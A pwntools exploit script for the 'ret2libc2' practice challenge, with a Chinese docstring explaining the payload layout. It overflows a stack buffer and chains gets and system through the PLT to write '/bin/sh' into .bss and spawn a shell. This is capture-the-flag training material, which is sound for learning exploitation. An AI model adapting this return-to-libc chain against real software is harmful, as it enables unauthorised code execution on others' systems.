#!/usr/bin/env python3
"""ret2libc2：有 system@plt，但没有 "/bin/sh"。

利用 gets 把 "/bin/sh" 写到 .bss，再用 system 读取：
    gets(buf2)  ->  pop ebx; ret 清理 gets 的参数
    system(buf2)
payload 栈布局：
    112 填充 | gets@plt | pop_ebx | buf2 | system@plt | 0xdeadbeef | buf2
"""
from pwn import args, flat

from common import prove_shell, show, start, target

elf = target("ret2libc2")

OFFSET = 0x6C + 4
GETS_PLT = elf.plt["gets"]
SYSTEM_PLT = elf.plt["system"]
POP_EBX = 0x0804843D
BUF2 = 0x0804A080

payload = flat(
    b"A" * OFFSET,
    GETS_PLT, POP_EBX, BUF2,
    SYSTEM_PLT, 0xDEADBEEF, BUF2,
)

sh = start("ret2libc2")
sh.recvuntil(b"?")
sh.sendline(payload)
sh.sendline(b"/bin/sh")

if args.INTERACTIVE:
    sh.interactive()
else:
    show(prove_shell(sh))
